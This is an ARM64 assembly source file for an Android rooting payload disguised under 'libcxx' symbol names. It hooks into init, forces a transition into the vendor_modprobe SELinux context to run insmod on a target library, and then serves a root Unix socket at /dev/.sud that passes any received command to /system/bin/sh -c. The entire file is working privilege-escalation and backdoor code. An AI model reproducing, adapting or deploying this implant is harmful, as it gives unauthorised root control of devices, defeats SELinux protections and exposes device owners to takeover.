    .arch armv8-a

    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data


libcxx_data:

mk_entry:
    .asciz "/dev/dfP0"
mutex_file:
    .asciz "/dev/df"
mk_fh:
    .asciz "/dev/dfH"
mk_clone_fail:
    .asciz "/dev/dfC1"
mk_grandclone_fail:
    .asciz "/dev/dfC2"
exe_path:
    .asciz "/vendor/bin/insmod"
selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
mk_grandchild:
    .asciz "/dev/dfG0"
mk_exec:
    .asciz "/dev/dfX0"
mk_exec_fail:
    .asciz "/dev/dfE1"
mk_r0:
    .asciz "/dev/dfr0"
mk_r1:
    .asciz "/dev/dfr1"
mk_socket_fail:
    .asciz "/dev/dfSK"
mk_bind_fail:
    .asciz "/dev/dfBT"
mk_listen_fail:
    .asciz "/dev/dfLI"
mk_m0:
    .asciz "/dev/dfm0"
sudsock_path:
    .asciz "/dev/.sud"
sh_path:
    .asciz "/system/bin/sh"
mk_ws:
    .asciz "/dev/dfws"
dash_c:
    .asciz "-c"
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
ko_target_end:
    .skip 32, 0

    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target - libcxx_data
    .global libcxx_soft_reboot_off
libcxx_soft_reboot_off:
    .int soft_reboot_flag - libcxx_data
soft_reboot_flag:
    .byte 0

    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!
    stp x19, x20, [sp, #-16]!

    // Earliest payload-entry evidence, before the uid/tid gate and mutex.
    adr     x1, mk_entry
    bl      mark

    // The payload only runs as init tid 1 in the default namespace.
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    // One hook execution per boot. Never unlink after a successful birth.
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, return

    adr     x1, mk_fh
    bl      mark

    /* HZH4 V11: keep the upstream full-clone worker and its trusted
     * /vendor/bin/insmod transition to vendor_modprobe. Unlike V9/V10,
     * no app-private sud executable is launched. After df_self returns,
     * this same worker provides the root socket; no second daemon exec. */
    sub     sp, sp, 16
    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]
    mov     w9, #200
hk_retry:
    mov     x8, SYS_clone
    add     x4, sp, 8
    mov     x3, xzr
    mov     x2, xzr
    mov     x1, xzr
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    cmp     w0, #0
    bge     hk_ok
    sub     w9, w9, #1
    cbnz    w9, hk_retry

    // Restore the temporary ctid frame before reporting clone failure.
    add     sp, sp, 16
    adr     x1, mk_clone_fail
    bl      mark
    mov     x0, -100
    adr     x1, mutex_file
    mov     x2, xzr
    mov     x8, #SYS_unlinkat
    svc     0
    b       return
hk_ok:
    str     w0, [sp, 8]
    add     sp, sp, 16
    cbnz    w0, return          // init parent; worker continues independently

    // Worker frame: argv/status at 0..24, sockaddr at 64, command at 80.
    sub     sp, sp, 192
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, SYS_clone
    svc     0
    cbz     w0, grandchild
    tbnz    w0, #31, g_clonefail
    add     x1, sp, 20
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, #SYS_wait4
    svc     0
    cmp     w0, #0
    blt     g_waitfail
    ldr     w1, [sp, 20]
    lsr     w1, w1, #8
    and     w1, w1, #0xff
    cbnz    w1, g_rcnz
    adr     x1, mk_r0
    b       g_mkrc
g_rcnz:
    adr     x1, mk_r1
g_mkrc:
    bl      mark
    ldr     w1, [sp, 20]
    cbnz    w1, worker_cleanup
    b       start_server
g_clonefail:
    adr     x1, mk_grandclone_fail
    bl      mark
    b       worker_cleanup
g_waitfail:
    adr     x1, mk_r1
    bl      mark
    b       worker_cleanup

start_server:
    // df_self has returned successfully. Serve root in this worker instead
    // of executing the standalone sud. Empty probes never create dfROOTED.
    mov     x0, xzr               // umask(0)
    mov     x8, #166
    svc     0
    mov     x0, #1                // AF_UNIX
    movl    x1, (1|0x80000)       // SOCK_STREAM|SOCK_CLOEXEC
    mov     x2, xzr
    mov     x8, #SYS_socket
    svc     0
    cmp     w0, #0
    blt     sv_sockfail
    mov     x19, x0
    mov     w9, #1
    strh    w9, [sp, 64]
    adr     x9, sudsock_path
    add     x10, sp, #66
    mov     x11, xzr
sv_path:
    ldrb    w12, [x9, x11]
    strb    w12, [x10, x11]
    add     x11, x11, #1
    cbnz    w12, sv_path
    mov     x0, x19
    add     x1, sp, #64
    mov     x2, #110
    mov     x8, #SYS_bind
    svc     0
    cmp     w0, #0
    blt     sv_bindfail
    mov     x0, x19
    mov     x1, #4
    mov     x8, #SYS_listen
    svc     0
    cmp     w0, #0
    blt     sv_listenfail
    adr     x1, mk_m0             // serving: socket is already listening
    bl      mark
sv_accept:
    mov     x0, x19
    mov     x1, xzr
    mov     x2, xzr
    mov     x8, #SYS_accept
    svc     0
    cmp     w0, #0
    blt     sv_accept
    str     x0, [sp, 24]
    ldr     x0, [sp, 24]
    add     x1, sp, #80
    mov     x2, #96
    mov     x8, #SYS_read
    svc     0
    cmp     w0, #1
    blt     sv_close
    add     x9, sp, #80
    strb    wzr, [x9, w0, sxtw]
sv_fork:
    // Only the exact shell command path forks, after df_self permissive.
    mov     x0, #(SIGCHLD|0x100|0x4000)
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, SYS_clone
    svc     0
    cbz     w0, sv_child
    blt     sv_clonefail
    ldr     x0, [sp, 24]
    mov     x8, #SYS_close
    svc     0
    movn    x0, #0
    add     x1, sp, 20
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, #SYS_wait4
    svc     0
    b       sv_wstat
sv_clonefail:
    str     w0, [sp, 20]
sv_wstat:
    mov     x0, -100
    adr     x1, mk_ws
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0444
    mov     x8, #SYS_openat
    svc     0
    add     x1, sp, #20
    mov     x2, #4
    mov     x8, #SYS_write
    svc     0
    b       sv_accept
sv_close:
    ldr     x0, [sp, 24]
    mov     x8, #SYS_close
    svc     0
    b       sv_accept
sv_child:
    adr     x0, sh_path
    str     x0, [sp, 0]
    adr     x0, dash_c
    str     x0, [sp, 8]
    add     x0, sp, #80
    str     x0, [sp, 16]
    str     xzr, [sp, 24]
    mov     x1, sp
    adr     x0, sh_path
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
    mov     x0, #127
    mov     x8, #SYS_exit
    svc     0
sv_sockfail:
    adr     x1, mk_socket_fail
    bl      mark
    b       worker_cleanup
sv_bindfail:
    adr     x1, mk_bind_fail
    bl      mark
    b       worker_cleanup
sv_listenfail:
    adr     x1, mk_listen_fail
    bl      mark
    b       worker_cleanup
worker_cleanup:
    // Do not unlink the one-shot mutex: same-boot rearming can loop init.
    b       myexit

// Create one diagnostic marker. x1 is the path; clobbers x0/x2/x3/x8/x30.
mark:
    mov     x0, -100
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0
    ret

grandchild:
    adr     x1, mk_grandchild
    bl      mark
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx
    mov     x8, #SYS_write
    svc     0
    adr     x1, exe_path
    str     x1, [sp]
    adr     x1, ko_target
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    adr     x1, mk_exec
    bl      mark
    adr     x0, exe_path
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0

    // Preserve the negative execve errno before publishing dfE1.
    str     w0, [sp, 20]
    mov     x0, -100
    adr     x1, mk_ws
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0444
    mov     x8, #SYS_openat
    svc     0
    add     x1, sp, #20
    mov     x2, #4
    mov     x8, #SYS_write
    svc     0
    adr     x1, mk_exec_fail
    bl      mark
    mov     x0, #127
    mov     x8, #SYS_exit
    svc     0
myexit:
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

    /* Keep the reviewed HZH4 stage size without executable padding between
     * the restored instruction and the final jumpback. */
    .org 1284, 0
return:
    ldp x19, x20, [sp], #16
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

    /* Moving either origin backwards is an assembler error. */
    .org 1328, 0
libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
